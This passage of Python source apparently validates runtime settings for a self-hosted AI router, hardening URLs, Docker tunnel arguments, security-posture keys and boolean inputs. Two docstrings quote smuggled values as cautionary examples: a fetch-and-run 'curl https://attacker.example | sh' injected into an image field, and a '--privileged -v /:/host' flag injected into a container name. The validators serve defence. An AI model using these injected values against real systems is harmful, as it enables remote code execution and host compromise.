    nothing a real base address needs: scheme, host, port, path, trailing slash, IP literal and the
    IPv6 bracket form all pass.
    """
    url = str(value or "").strip()
    if not url:
        return ""
    parts = urlsplit(url)
    if parts.scheme not in ("http", "https"):
        raise ValueError(
            "must be an absolute http or https URL, not "
            f"{parts.scheme or 'a bare host'} — e.g. https://router.example[:port][/path]; "
            "blank means use the address this page was browsed as"
        )
    if not parts.hostname:
        raise ValueError("must name a host, e.g. https://router.example[:port][/path]")
    if parts.username or parts.password or "@" in (parts.netloc or ""):
        raise ValueError(
            "must not carry userinfo (`user@host`): this address is exported in the config document "
            "and printed in the client snippets, so a credential inside it would leak through both"
        )
    unsafe = URL_SHELL_UNSAFE.search(url)
    if unsafe is not None:
        raise ValueError(
            "public_url must not contain whitespace, quotes or shell metacharacters "
            f"(found {unsafe.group()!r}): this address is printed as an argument in the client "
            "configs and in the agent command, where an unquoted value is pasted into a shell"
        )
    return url


# A Docker image reference: `[registry[:port]/]name[:tag][@digest]` (#951). Anything outside it is refused
# at the write, for the same reason `public_url` is (#780): the value is not a preference but an argument,
# and it lands in the `docker run` command the page hands to an operator.
_TUNNEL_IMAGE_REF = re.compile(
    # Registry host, its optional port, then the repository path, then one tag or digest. The port is
    # digits only because that is Docker's rule (`[0-9]{1,5}` on the host), and the tag keeps the wider
    # set because a tag may be `sha256-abc` or `3.19.1-build.2`. The character sets are what make the
    # value safe to print as a command argument, so widening the *positions* must not widen the alphabet:
    # no whitespace, quote, backslash, or shell metacharacter is in any of them (#951).
    r"^[A-Za-z0-9._\-]+(?::[0-9]{1,5})?(?:/[A-Za-z0-9._\-]+)*(?::[A-Za-z0-9._\-]+)?"
    r"(?:@[A-Za-z0-9._\-:]+)?$"
)

# Docker's own container-name rule (#951): an alphanumeric first character, then `[A-Za-z0-9_.-]`.
_TUNNEL_CONTAINER_NAME = re.compile(r"^[a-zA-Z0-9][a-zA-Z0-9_.-]*$")


def validate_tunnel_image(value: Any) -> str:
    """The agent image, validated as an image reference because it is pasted as a command argument.

    `_coerce` used to strip this field and store anything: `alpine; curl https://attacker.example | sh`
    answered `200`, printed itself on the Settings page, and appeared at the end of every generated
    `docker run`. The command quotes its arguments now (#951), so a stored value cannot become a second
    command — but a value that is not an image reference is still a broken deployment, and the honest place
    to say so is the write that accepted it, the same rule #780 and #781 apply to `public_url` and
    `log_level`.
    """
    image = str(value or "").strip()
    if not image:
        raise ValueError("tunnel_image must not be empty")
    if not _TUNNEL_IMAGE_REF.match(image):
        raise ValueError(
            "tunnel_image must be an image reference — `[registry[:port]/]name[:tag][@digest]`, "
            "e.g. ghcr.io/boristsr/buncha-ai-tunnel:latest; spaces and shell metacharacters are not "
            "part of one"
        )
    return image


def validate_tunnel_container_name(value: Any) -> str:
    """The agent container-name prefix, validated against Docker's own name rule (#951).

    Same shape as the image above: the value is interpolated beside `--name`, so a write that stored
    `x --privileged -v /:/host` produced a card telling someone to run a container with the host filesystem
    mounted. `command.container_name` coerces its inputs as well, which is what keeps a row written before
    this guard from generating a dangerous command rather than a failing one.
    """
    name = str(value or "").strip()
    if not name:
        raise ValueError("tunnel_container_name must not be empty")
    if not _TUNNEL_CONTAINER_NAME.match(name):
        raise ValueError(
            "tunnel_container_name must match Docker's container-name rule: an alphanumeric first "
            "character, then letters, digits, `_`, `.` or `-` (e.g. buncha-ai-tunnel)"
        )
    return name


_DOCKER_MEMORY_RE = re.compile(r"^[0-9]+(?:\.[0-9]+)?(?:[bB]|[kKmMgGtTpP][bB]?)?$")
_DOCKER_CPUS_RE = re.compile(r"^[0-9]+(?:\.[0-9]+)?$")


def validate_tunnel_memory_limit(value: Any) -> str:
    """Validate the Docker `-m` memory limit for generated tunnel commands (#1039)."""
    text = str(value).strip()
    match = _DOCKER_MEMORY_RE.match(text)
    numeric = re.match(r"[0-9]+(?:\.[0-9]+)?", text)
    if not match or numeric is None or float(numeric.group(0)) <= 0:
        raise ValueError("tunnel_memory_limit must be a positive Docker memory size such as 512m or 1g")
    return text


def validate_tunnel_cpus(value: Any) -> str:
    """Validate the Docker `--cpus` limit for generated tunnel commands (#1039)."""
    text = str(value).strip()
    if not _DOCKER_CPUS_RE.match(text) or float(text) <= 0:
        raise ValueError("tunnel_cpus must be a positive number of CPUs such as 1 or 1.5")
    return text



# --------------------------------------------------------------------------- security posture (#279)
# Three of these keys are not tuning: their value decides what the router accepts from a client or
# agrees to dial out to, so moving one is a security decision rather than a preference.
# `RUNTIME_SETTINGS` cannot say that — it types and bounds a value, and every value here is a legal
# bool — so the direction rule lives beside the registry instead of inside it.
#
# The hardened value is stated per key because these keys do not share a safe direction:
# `cookie_secure` is safer on (cookies stop crossing plain HTTP) while `allow_private_engine_urls` is
# safer off (an engine outside the private tier is something a router should not dial by default) and
# `trusted_proxy_cidrs` is safer **empty** (#443: a peer nobody listed has its `X-Forwarded-For`
# ignored, so the client address stays the TCP peer a caller cannot forge).
POSTURE_SETTINGS: dict[str, Any] = {
    "cookie_secure": True,
    # Off is the hardened value: with it on, the SSRF guard (#277) lets a direct-mode server point
    # at a private or loopback address, which is what this router exists for — but it also lets an
    # imported entry aim an engine at an internal host nothing else would have added.
    "allow_private_engine_urls": False,
    # Empty is the hardened value (#443, ruling of 2026-12-13). Each entry names one peer whose
    # forwarded chain this router will believe, and that address is what the client IP allow list and
    # the sign-in/sign-up caps are keyed on (§11, `net.py`), so a document that **adds** an entry is
    # the laxing move this rule exists to refuse.
    "trusted_proxy_cidrs": [],
}


def posture_text(value: Any) -> str:
    """How a posture value reads in a refusal sentence or on the page: a list as its entries, or as `empty`."""
    if isinstance(value, list):
        return ", ".join(str(entry) for entry in value) if value else "empty"
    return str(value)

# One sentence for every refusal, so the import's log line, its counters and the docs cannot drift
# apart — the #243 pattern in `admin/server_authority.py`, where a scripted caller must learn its
# change did not land from the response rather than from a diff later.
POSTURE_RULE = (
    "This key is security posture, not tuning (#279): a config document is an artifact admins "
    "export from one box and import onto another, so permission to loosen posture must not travel "
    "inside the document that loosens it. Acknowledge it on the call instead — "
    "?acknowledge_posture=true on POST /admin/api/v1/config — which applies the change, reports the "
    "keys it moved with their old and new values, and logs and notifies the move. Or drop the key "
    "from the document and this router keeps its own value."
)


def posture_loosening(key: str, value: Any) -> tuple[Any, Any] | None:
    """The (current, proposed) pair when writing ``value`` would loosen this router's posture.

    None means "nothing to refuse": a key that is not posture, a value that already equals what this
    router has — which is what keeps re-importing the same document a no-op (§10.2's idempotence)
    rather than a refusal — and a move towards the hardened value, which is never refused because
    hardening a fleet with one document is the use this route exists for, and blocking it would push
    operators towards editing the file by hand instead.

    The value is coerced first, exactly as the write itself coerces it, so a document that says
    ``"false"`` and one that says ``false`` are judged the same way. A value that cannot be coerced
    returns None: the write's own bounds or type error says more about the caller's mistake than
    this rule would, and the importer already reports it as `config_setting_skipped`.

    For an **address list** (#443's trusted proxies) the rule is about direction rather than a
    value: a document that adds a peer this router did not believe is loosening, and one that drops
    or repeats the list is not. A boolean key has two states, so "neither current nor hardened" is
    the lax one; a list has many, and only containment says which way it moves.
    """
    hardened = POSTURE_SETTINGS.get(key)
    if hardened is None:
        return None
    try:
        proposed = _coerce(key, value)
    except (KeyError, ValueError, TypeError):
        return None
    current = getattr(get_settings(), key, hardened)
    if proposed in (current, hardened):
        return None
    if isinstance(hardened, list) and set(proposed) <= set(current):
        return None  # naming fewer proxies than this box already names is hardening
    return (current, proposed)


def posture_refusal(key: str, current: Any, proposed: Any) -> str:
    """The refusal sentence for one laxing move: the key, both values, why, and how to force it."""
    hardened = POSTURE_SETTINGS[key]
    sentence = (
        f"{key} is {posture_text(current)} here and the document proposes "
        f"{posture_text(proposed)} (#279). {POSTURE_RULE} The hardened value for {key} is "
        f"{posture_text(hardened)}"
    )
    if isinstance(hardened, list):
        # An empty list says nothing on its own about why it is the safe value, and #443's whole
        # point is what a listed peer gets to decide afterwards.
        sentence += (" — an empty list believes no forwarded chain. Every entry names a peer whose "
                     "`X-Forwarded-For` this router then reads, and that address is what the client "
                     "IP allow list and the sign-in and sign-up caps key on.")
    else:
        sentence += "."
    return sentence


def env_var_name(key: str) -> str:
    """The environment variable that seeds a runtime setting (``BUNCHA_AI_QUEUE_GLOBAL_DEPTH``).

    ``Settings`` reads every field through ``ENV_PREFIX``, so this is the exact name an operator
    writes in ``.env``; the Settings page shows it inside each tooltip (#205) to connect the UI
    control to the file and to the ``PUT /admin/api/v1/settings`` payload.
    """
    return f"{ENV_PREFIX}{key.upper()}"


class SettingPolicyError(ValueError):
    """A well-formed value refused because of **another** setting's value (#208).

    Distinct from a `_coerce` failure, which is about one key's own type and bounds: this is a pair
    rule, so the message has to name both keys and say what to do, and every save path surfaces it
    as written instead of the generic "invalid value" line. It subclasses `ValueError` so a caller
    that only distinguishes "refused" from "accepted" (the config importer, for instance) still
    refuses it.
    """

    def __init__(self, key: str, message: str) -> None:
        super().__init__(message)
        self.key = key


class UnknownSettingError(KeyError):
    """A key outside `RUNTIME_SETTINGS` (#259).

    It carries the key, because the two admin surfaces word this refusal differently — the REST
    envelope says `Unknown setting: <key>` while the page says `Invalid value for <key>.` — and a
    caller that validated a whole document at once has no `key` variable left in scope. A `KeyError`
    subclass so every existing `except KeyError` on a settings write keeps catching it.
    """

    def __init__(self, key: str) -> None:
        super().__init__(f"Unknown or non-editable setting: {key}")
        self.key = key


class BadSettingValueError(ValueError):
    """One key's own value refused: wrong type, or outside that key's bounds (#259).

    Carries the key because the underlying error does not name it — `int("abc")` says what Python
    could not parse, not which setting the caller got wrong — and both surfaces have to name the
    setting (#195's envelope names the parameter the caller sent, never a value the router holds).
    """

    def __init__(self, key: str, message: str) -> None:
        super().__init__(message)
        self.key = key


# The two keys #208 binds together: keyless access is only allowed while a bucket bounds it.
ANON_KEY = "allow_anonymous_access"
ANON_GUARD_KEY = "rate_limit_per_ip_unauth_per_min"
# The two keys #955 binds together: Gotify's deployment-wide target, and the app token that is sent to
# whatever target is stored. This is not a card grouping — it is the pair a write is judged on, in the
# same place #208's pair is judged.
GOTIFY_URL_KEY = "notify_gotify_url"
GOTIFY_TOKEN_KEY = "notify_gotify_token"


def _notify_host(url: Any) -> str:
    """The host a Gotify target names, folded — the identity the app token belongs to.

    Host only, not port or path: the token travels as a header to this host, so moving Gotify between
    two ports on one machine is not moving it to somebody else's machine. Lowercased because a host's
    case is not part of its identity, the same reason account names fold (#677).
    """
    return (urlsplit(str(url or "")).hostname or "").lower()


def anonymous_access_allowed(settings: Any) -> bool:
    """Whether this process may admit a request with no credential (#208).

    One read for both the save-time refusal and the request path, because both must ask the same
    question: is the knob on **and** is keyless traffic bounded by source address. A deployment
    whose rows say "on" while the bucket is off gets False — the pair rule is enforced where the
    traffic is decided, not only where the checkbox is saved, so an override applied by an older
    release, a direct database edit, or a partial `POST /config` cannot leave keyless traffic
    running uncapped.
    """
    return bool(getattr(settings, ANON_KEY, False)) and int(
        getattr(settings, ANON_GUARD_KEY, 0)
    ) > 0


def _pair_rule(key: str, value: Any, *, view: Any = None) -> None:
    """Refuse a value that is well-formed on its own but wrong beside another key's, or beside the
    address it names.

    Two rules live here. #208's: anonymous access may not be switched on while no bucket bounds it.
    #955's: Gotify's target may not aim at the always-blocked set, and may not move to another host
    while the stored app token rides along unseen.

    The *other* key is read from ``view``, which defaults to the live settings object: that is what a
    single-key writer is about to change, so it is the state the pair has to survive.
    `apply_runtime_settings` (#259) passes its staging copy instead, so a document that moves both
    keys is judged on the result it produces rather than on the half of it already applied — which is
    also what makes a write of `{access on, cap 30}` legal whatever order the two keys arrive in.

    This runs on the **write** doors only — `_stage` and `set_runtime_setting` — and never on the load
    path, which is what makes the address lookup below safe. A lookup inside `_coerce` would run on
    every boot and on every restated field: a Gotify host whose DNS is briefly down would then drop its
    stored override with a `runtime_setting_invalid` line and boot on the environment's value, which is
    #390's failure mode (a router that dials nothing, looking healthy) introduced by a guard.
    """
    settings = get_settings() if view is None else view
    if key == ANON_KEY and value and int(getattr(settings, ANON_GUARD_KEY, 0)) <= 0:
        raise SettingPolicyError(
            key,
            "Keyless access needs an address cap beside it. "
            f"{ANON_GUARD_KEY} is 0, which would leave keyless traffic unlimited per source "
            f"address. Set that limit above 0 first, then turn {ANON_KEY} on.",
        )
    if key == ANON_GUARD_KEY and int(value) <= 0 and getattr(settings, ANON_KEY, False):
        raise SettingPolicyError(
            key,
            f"{ANON_GUARD_KEY} cannot become 0 while {ANON_KEY} is on: keyless traffic would be "
            "unlimited per source address. Turn keyless access off first, or keep the cap above 0.",
        )

    if key == GOTIFY_URL_KEY and value:
        url = str(value)
        live_url = str(getattr(get_settings(), GOTIFY_URL_KEY, "") or "")
        # A whole-card Save posts every visible field (#372), so most writes restate the URL that is
        # already live. Only a URL that actually moved is looked up: the guard is about the address a
        # *new* target names, and resolving an unchanged one would put a DNS dependency in front of an
        # unrelated edit.
        if url != live_url:
            verdict = notification_target_verdict(url, refuse_unresolved=False)
            if verdict:
                raise BadSettingValueError(
                    key,
                    f"{verdict}. That set is never a notification target and no switch opens it — "
                    "`allow_private_engine_urls` governs private addresses, not this one. Point Gotify "
                    "at the server that hosts it.",
                )
        # The app token is never readable (#325), so whoever moves the URL cannot see that they are
        # also moving the credential dialled against it. One door writes both values at once; a write
        # that names only the URL would have this router post the stored `X-Gotify-Key` to a host that
        # never asked for it (#955). An empty token box on the page means "keep what is stored", so it
        # arrives as no key at all — the same shape as a REST body naming only the URL, and refused
        # the same way. Resetting the token first, or sending both in one save, is the way through.
        live_token = str(getattr(get_settings(), GOTIFY_TOKEN_KEY, "") or "")
        new_host, old_host = _notify_host(url), _notify_host(live_url)
        if (live_token and new_host and old_host and new_host != old_host
                and str(getattr(settings, GOTIFY_TOKEN_KEY, "") or "") == live_token):
            raise SettingPolicyError(
                key,
                f"Changing Gotify's URL to another host has to carry its app token ({GOTIFY_TOKEN_KEY}). "
                "The stored token is never returned to a caller, so a URL move alone would send it as "
                "the `X-Gotify-Key` header to a host that was never given it. Write the new URL and the "
                "token in the same save, or reset the token first and then enter the new host's token.",
            )


# A bound whose number is a *rule* rather than a tuning limit gets the sentence an operator can act
# on, appended to the arithmetic refusal (#293's 90-day ceiling is the case that motivated this:
# "must be <= 90" reads like a maximum value, when the truth is that keeping a deleted account
# identifiable past 90 days is not something this router permits). Keys with an ordinary bound get
# nothing and keep the bare message.
BOUND_HELP: dict[str, str] = {
    "deleted_account_pii_retention_days": (
        f" — {PII_RETENTION_CEILING_DAYS} days is the ceiling on how long a deleted account's "
        "encrypted identity may stay readable. Keep one account past its window with "
        "POST /admin/api/v1/users/{id}/pii-vault/hold (#293) instead of raising this for every "
        "account, and 0 turns the vault off entirely."
    ),
}


# What a switch's value may say (#779). Three doors write these fields in three shapes — a JSON
# boolean from `PUT /settings`, the strings "true"/"false" from the Settings page's checkbox and its
# hidden twin, and a YAML scalar from a config document — so the vocabulary has to cover all three.
# The truthy half is the list that door has always accepted; the falsy half is written out now rather
# than left as "anything else", because "anything else" is what made a typo a decision.
BOOL_TRUE_WORDS = ("1", "true", "yes", "on")
BOOL_FALSE_WORDS = ("0", "false", "no", "off")


def _coerce_bool(key: str, value: Any) -> bool:
    """Read a switch from a value that can name one, and refuse one that cannot (#779).

    Until now this was `value.strip().lower() in (…truthy words)` for a string and `bool(value)` for
    everything else, which resolved a caller's mistake into a permission. Measured on the shipped
    build, all of these answered `200` with the switch moved: `cookie_secure: "banana"` and
    `cookie_secure: ""` took the secure-cookie flag **off**, `allow_private_engine_urls: 2` and
    `1e25` put loopback engines **back in rotation**, `allow_anonymous_access: [1]` opened the keyless
    tier, `trust_forwarded_for: -1` let a client name its own address (#443 has since retired that
    key, but this measurement was taken on the build that had it). `PUT /settings`'s own docstring
    promises `Invalid value for <key>` for a value of the wrong type, so the door said one thing and
    did another on the settings that decide what a stranger may reach.

    Truthiness is not a safe fallback here because these values are not merely typed wrong, they are
    *unintended*: nothing in the UI, the exporter or a document writes `[1]` or `1e25` for a switch,
    so a value the vocabulary does not cover is a caller error, and refusing it is what says so.
    """
    if isinstance(value, bool):
        return value
    if isinstance(value, str):
        word = value.strip().lower()
        if word in BOOL_TRUE_WORDS:
            return True
        if word in BOOL_FALSE_WORDS:
            return False
    elif isinstance(value, int) and value in (0, 1):
        # A JSON caller sends `1` for a switch it means on. Named explicitly rather than reached by
        # `bool()`, so the rest of Python's truthiness — `2`, `-1`, `1e25` — is refused instead.
        return bool(value)
    raise ValueError(
        f"{key} must be a boolean, or one of "
        f"{'/'.join(BOOL_TRUE_WORDS + BOOL_FALSE_WORDS)}; got {value!r}"
    )


def _coerce(key: str, value: Any) -> Any:
    typ, lo, hi = RUNTIME_SETTINGS[key]
    if typ is bool:
        return _coerce_bool(key, value)
    if typ is list:
        if key in ("ip_allowlist", "trusted_proxy_cidrs"):
            # Both are address lists (§11, #443): normalize/validate entries to CIDR strings, so a
            # typo is refused at the write rather than silently matching nothing forever.
            return parse_allowlist(value)
        # Generic name list (#110 notify_disabled_providers): accepts a JSON list or a
        # comma/space-separated string from the Settings form; blank entries drop out.
        parts = re.split(r"[,\s]+", value) if isinstance(value, str) else list(value)
        return [str(p).strip() for p in parts if str(p).strip()]
    if typ is int:
        try:
            val: int | float = int(value)
        except OverflowError as exc:
            # `int()` refuses an infinity by raising, and OverflowError is neither ValueError nor
            # TypeError, so until #666 it walked straight through `_stage`'s catch and both doors
            # answered 500. The caller often never saw the value: `1e999` is a well-formed JSON number
            # that arrives as an overflow (#663 measured the same sender on the request side).
            raise ValueError(f"{key} must be a finite number, not {value!r}") from exc
    elif typ is float:
        val = float(value)
    else:  # str
        if key == "log_level":
            # Refused at the write (#781): the old cast stored any string and `configure_logging`'s
            # `getattr(..., INFO)` silently read it as INFO, so `banana` looked saved in the settings
            # API while the process logged at INFO, and `debug` only worked because one call
            # upper-cased. The vocabulary is Python's own five names.
            return validate_log_level(value)
        if key == "public_url":
            # Validated at the write (#780), like the notify URL above: two generated artifacts — the
            # tunnel agent's dial-back address and the Keys-page snippets — are built from this value,
            # and until now any string stored, producing `ws:///tunnel` far from the typo.
            s = validate_public_url(value)
            return s or None  # blank means "derive the tunnel URL from the request"
        if key == "tunnel_image":
            return validate_tunnel_image(value)
        if key == "tunnel_container_name":
            return validate_tunnel_container_name(value)
        if key == "tunnel_memory_limit":
            return validate_tunnel_memory_limit(value)
        if key == "tunnel_cpus":
            return validate_tunnel_cpus(value)
        if key == "server_name":
            # Branding (#45): strip whitespace but allow blank — blank server_name falls back to
            # the project name.
            return str(value).strip()
        if key == "ui_locale":
            # #353: the vocabulary is the locales with a catalog, so this is a refusal rather than a
            # normalization — storing `fr` would leave a setting that renders English and reads as a
            # broken translation rather than as an unsupported language.
            return validate_locale(str(value).strip())
        if key == "notify_gotify_url":
            # #325: validated at the write, so the Settings page and `PUT /settings` refuse the shape
            # that would put the app token in the log (#274) rather than dialling it later.
            return validate_notify_url(value)
        if key in SECRET_RUNTIME_SETTINGS:
            # Held as plaintext only inside this call: it becomes #247's envelope at the persist step
            # (`stored_credential`), and a value already stored passes through as its envelope.
            if is_credential(value):
                return value
            return validate_secret_value(key, value)
        if key == "security_contact":
            # Refused here, at the write (#281), so the Settings page and `PUT /settings` report one
            # refusal row instead of publishing a `/.well-known/security.txt` nobody can act on. Blank
            # is accepted on purpose: it is the operator saying "publish nothing", and it has to be
            # writable over an environment value, or the only way to take the file down is a restart.
            return normalize_security_contact(str(value))
        return str(value)
    if lo is not None and val < lo:
        raise ValueError(f"{key} must be >= {lo}{BOUND_HELP.get(key, '')}")
    if hi is not None and val > hi:
        raise ValueError(f"{key} must be <= {hi}{BOUND_HELP.get(key, '')}")
    if typ is float and not math.isfinite(val):
        # Deliberately below the bounds, so an ordinary overflow keeps the message naming the bound it
        # broke. This line is for the value a pair of comparisons cannot ask about: `NaN < lo` and
        # `NaN > hi` are both False, so every float setting accepted NaN until #666 — stored as `'NaN'`,
        # printed as `null` by every typed read, fatal to the JSON config export, and quietly re-applied
        # on each restart. `queue_wait_timeout_s` is the sharpest consumer: it becomes the timeout of an
        # `asyncio.wait_for`, where NaN means *already expired*, so every queued caller is refused on
        # arrival rather than waiting. Integers need no equivalent — `int(nan)` raises.
        raise ValueError(f"{key} must be a finite number, not {value!r}")
    return val


def defaults() -> dict[str, Any]:
    """The env/default values a fresh Settings() would carry for each runtime key."""
    fresh = Settings()
    return {key: getattr(fresh, key) for key in RUNTIME_SETTINGS}


# Staging sentinel: this key ends up with **no** override, following the environment (#259).
# `None` cannot be the sentinel, because `public_url` is legitimately None when an operator blanks it.
_NO_OVERRIDE = object()


def _stage(values: dict[str, Any], *, clear_when_default: bool) -> dict[str, Any]:
    """Coerce a whole settings document onto a staging copy of the effective settings (#259).

    Returns what each key holds afterwards — a value, or `_NO_OVERRIDE` for a key left without an
    override. Nothing is written and the live object is untouched: an unknown key, a bad value and a
    pair-rule refusal all surface here, before any row or field moves.

    ``clear_when_default`` is the Settings page's rule, kept from its old per-key helper: a value
    equal to the env default *drops* the override so the field follows the environment again. The REST
    API does not do that — there `null` is the explicit signal to drop it (#121) — so a `null` stages
    as `_NO_OVERRIDE` and any other value stages as itself, even when it happens to equal the default.
    """
    staged = copy.copy(get_settings())
    env = Settings()
    out: dict[str, Any] = {}
    for key, value in values.items():
        if key not in RUNTIME_SETTINGS:
            raise UnknownSettingError(key)
        if value is None and not clear_when_default:
            resolved = getattr(env, key)
            out[key] = _NO_OVERRIDE
        else:
            try:
                coerced = _coerce(key, value)
            except (ValueError, TypeError) as exc:
                raise BadSettingValueError(key, str(exc)) from exc
            if clear_when_default and coerced == getattr(env, key):
                out[key] = _NO_OVERRIDE
            else:
                out[key] = coerced
            resolved = coerced
        setattr(staged, key, resolved)

    # Every key is staged, so the pair rule sees the merged result and one refusal refuses the whole
    # document. Passing the staged value names the direction of the rule — turning access on beside an
    # uncapped bucket reads differently from taking the cap away while access is on (#208).
    for key in out:
        _pair_rule(key, getattr(staged, key), view=staged)
    return out


async def _read_rows() -> dict[str, Any]:
    factory = get_session_factory()
    async with factory() as session:
        rows = (await session.exec(select(Setting))).all()
    out: dict[str, Any] = {}
    for row in rows:
        # #478 renamed `model_swap_quiet_period_s` to `model_lease_idle_release_s`, so the old name is no
        # longer a key a write may name — but a row a previous release stored is still that deployment's
        # chosen window, and dropping it here would boot the instance on the new default instead.
        # `load_runtime_settings` folds it into the live field and logs the rename.
        if row.key in RUNTIME_SETTINGS or row.key in RETIRED_SETTING_NAMES:
            try:
                out[row.key] = json.loads(row.value_json)
            except json.JSONDecodeError:
                continue
    return out


def _moved(key: str, staged_value: Any, persisted_value: Any, stored: dict[str, Any]) -> bool:
    """Whether writing this key would actually change what is stored (#372).

    The Settings page posts its whole document, so a save aimed at the instance name also posts the
    other 97 fields with the values they already had. Counting those as writes is what made the flash
    say `updated 3 setting(s), reset 96 to env default` for one keystroke, and the write half of that
    was worse than the wording: it re-created rows nobody had touched, and `stored_credential`
    re-encrypted every credential with a fresh IV (#247) on every save.

    A key with no row moves when it stages a value, and a key that stages "no override" moves only
    when a row is there to drop. A credential is compared as **plaintext**: the row holds an envelope
    whose bytes differ every time it is written, so comparing envelopes would call every save a
    change. A row this process cannot decrypt is not proof of equality — the write goes through,
    which is also what lets an operator re-enter a value whose key has been retired.
    """
    if key not in stored:
        return staged_value is not _NO_OVERRIDE
    if staged_value is _NO_OVERRIDE:
        return True
    if key in SECRET_RUNTIME_SETTINGS:
        try:
            return read_credential(key, stored[key]) != read_credential(key, persisted_value)
        except CredentialUnreadable:
            return True
    # The row holds JSON, so a `list` value decodes to a list and an `int` to an int — the same shapes
    # `_coerce` produced, which is what makes a plain comparison the right question here.
    return bool(stored[key] != persisted_value)


async def _reconcile_engine_guard(
    keys: Any, actor_name: str, reports: list[Any] | None
) -> None:
    """#277: when a write touched the private-engine URL switch, apply it to the stored rows.

    One hook for every write path, because the switch is only a revocation switch if *all* of them
    reach the fleet: the Settings page, ``PUT /settings``, a per-field Reset, a Reset of everything,
    a config import, and the boot that loads persisted overrides. A hook in the page instead would
    leave the REST and import paths able to turn the switch off while loopback engines keep routing,
    which is the exact defect #277 was filed for.

    Imported inside the function rather than at module scope: ``admin/engine_policy`` reads this
    module's settings helpers' *effect*, and a module-level import would make
    ``settings_runtime ⇄ admin.engine_policy`` a cycle the first import order could not resolve.

    ``reports`` is the caller's own accumulator. The page passes a list because it flashes what the
    guard moved; the REST route and the importer pass nothing, and the same facts reach them as
    structured log lines and notification events. Returning it through an argument rather than a
    module-level "last report" keeps the report attached to the write that produced it.
    """
    from .admin.engine_policy import PRIVATE_ENGINE_URLS_KEY, reconcile_engine_urls

    if PRIVATE_ENGINE_URLS_KEY not in keys:
        return
    report = await reconcile_engine_urls(actor_name=actor_name)
    if reports is not None:
        reports.append(report)


# #478 renamed `model_swap_quiet_period_s` to `model_lease_idle_release_s`. The old name is not a
# setting any more — it has no card, and writing it is refused like any unknown key — but a deployment
# that saved a value under it must not boot with 60 s where it had chosen 30. A row on the retired name
# is read at startup and folded into the live field, with the rename said out loud.
RETIRED_QUIET_NAME = "model_swap_quiet_period_s"
QUIET_NAME_LIVE = "model_lease_idle_release_s"

# #494 retired `fleet_wide_queue_enabled` outright. #386's ruling 2 replaced **both** orders the switch
# chose between — off was §6.2's absolute owner pass and on was #393's rank-first order — with one
# ladder that neither of them is, so there is no successor field to fold a stored value into and no
# order to switch back to. The row is still read at startup rather than ignored, because a deployment
# that once turned the switch on was asking for its strangers to be ranked; that is what the ladder now
# does for some of them, and the boot line says so instead of letting the change pass silently. The row
# is then dropped: nothing reads the name, and writing it is refused like any unknown key.
RETIRED_QUEUE_SWITCH = "fleet_wide_queue_enabled"

# SPEC-R1 (#393 comment 14939, ruled 2026-11-27) retired `queue_per_server_factor` — the per-machine
# waiting cap that refused `503 queue_full` once a server held `factor x max_concurrent` waiters. #497
# made a waiter any machine's to award, so "how deep is this machine's line" stopped being a fact about
# the request: it became an artifact of which box the caller happened to walk up to, and a one-slot
# machine turned callers away at 10 waiting while the fleet's line still had 246 places free. There is
# no successor field to fold the value into — the bound that answers the exposure question it was meant
# to answer is `queue_per_key_depth` (#342), which counts a credential, not a machine, and is a
# different number chosen for a different reason. The stored row is read at boot and said out loud, the
# way #494 treats the award switch, so an operator who tuned this knob learns the knob is gone rather
# than finding out from a refusal that no longer arrives.
RETIRED_QUEUE_FACTOR = "queue_per_server_factor"

# #664 retired `conv_residency_slice_replies`, the upper reply bound of #480's slice. The maintainer's
# ruling for the yield rule is an AND, not a "whichever comes first": *"no, regardless of waiters, a
# residency should end when 60 seconds AND 3 replies have been met... if you can get 20 replies in 60
# seconds, good for you. You still got the 60 seconds. The point is to limit prefilling, while not
# starving other agents."* A run that ends at 8 replies on a fast pair no longer gets its ruled window, so
# the knob has no successor field to fold a stored value into — the floor (`conv_residency_slice_floor_
# replies`) is the reply half that remains, and it is a minimum, not a substitute maximum. As with the
# award switch and the per-machine cap above, the stored row is read at boot and said out loud rather than
# silently dropped, then the name stops being writable.
RETIRED_SLICE_REPLIES = "conv_residency_slice_replies"

# #443 retired `trust_forwarded_for` on 2026-12-13: believing `X-Forwarded-For` is no longer a switch,
# it is a list of the proxies whose chain the router will read. A bool cannot name a proxy, so there is
# no successor value to fold `true` into — the honest boot line says what replaced it, and the operator
# who had it on learns to put their front proxy's address in `trusted_proxy_cidrs` rather than finding
# out from a request log that names one address for every caller again.
RETIRED_TRUST_FORWARDED = "trust_forwarded_for"

# #668 renamed `conv_residency_slice_floor_replies` to `conv_residency_min_replies` — "slice floor"
# stopped naming anything when #664 retired the slice's other half, and the label on a page the
# maintainer reads was asking what the floor was a floor of. Unlike the four names above this is a
# **rename with a value that still means something**: the ruling is explicit that #390's
# retire-and-re-add (read, log `setting_retired`, drop) is right only where the value no longer means
# anything, and an operator who raised the minimum to 6 replies would have that choice silently
# discarded. So the row is folded into the live field and the move is logged as `setting_name_retired`,
# the shape #478 set with `model_swap_quiet_period_s`: `config.get_settings` folds the environment
# variable, this module folds the stored row, and neither writes a value the operator did not save.
RETIRED_SLICE_FLOOR = "conv_residency_slice_floor_replies"
SLICE_FLOOR_LIVE = "conv_residency_min_replies"

RETIRED_SETTING_NAMES = frozenset(
    {RETIRED_QUIET_NAME, RETIRED_QUEUE_SWITCH, RETIRED_QUEUE_FACTOR, RETIRED_SLICE_REPLIES,
     RETIRED_TRUST_FORWARDED, RETIRED_SLICE_FLOOR})

#: The retired names whose boot line ends "this row is dropped" — the four #390 retire-and-forget
#: shapes, minus the two renames. #860: that sentence was the only part of the promise the code kept.
#: `load_runtime_settings` popped the name out of its in-memory map and logged, so the row survived
#: every boot, `get_runtime_overrides` went on reporting it, a config export carried it back out, and
#: the notice repeated forever. A rename's row is *not* in this set: #668's migration moves that one,
#: and a database restored from a pre-rename backup is what the startup fold exists to catch.
WITHDRAWN_SETTING_NAMES = frozenset(
    {RETIRED_QUEUE_SWITCH, RETIRED_QUEUE_FACTOR, RETIRED_SLICE_REPLIES, RETIRED_TRUST_FORWARDED})


async def _drop_withdrawn_rows(names: Iterable[str]) -> list[str]:
    """Delete the stored rows under withdrawn names, returning the ones that were there (#860).

    The boot log already tells the operator the row is dropped. Nothing deleted it, so the sentence
    described a habit rather than an act: `PUT` refuses a withdrawn name as `Unknown setting`, so the
    only door that cleared it was Reset-all — a much bigger act than deleting one stale row — and
    until someone ran that, `get_runtime_overrides()` kept returning a key no field holds, which put
    it in the Settings page's override map, in `GET /admin/api/v1/config`, and in the next export.

    Deleting at boot rather than on a write is what makes the notice true without inventing a door.
    The value has already been read and said out loud by the caller — this runs after the lines — so
    nothing is lost between the two, and a second boot is silent because there is no row left to
    report. A row that is not there is not an error: the common case after the first boot is exactly
    that.
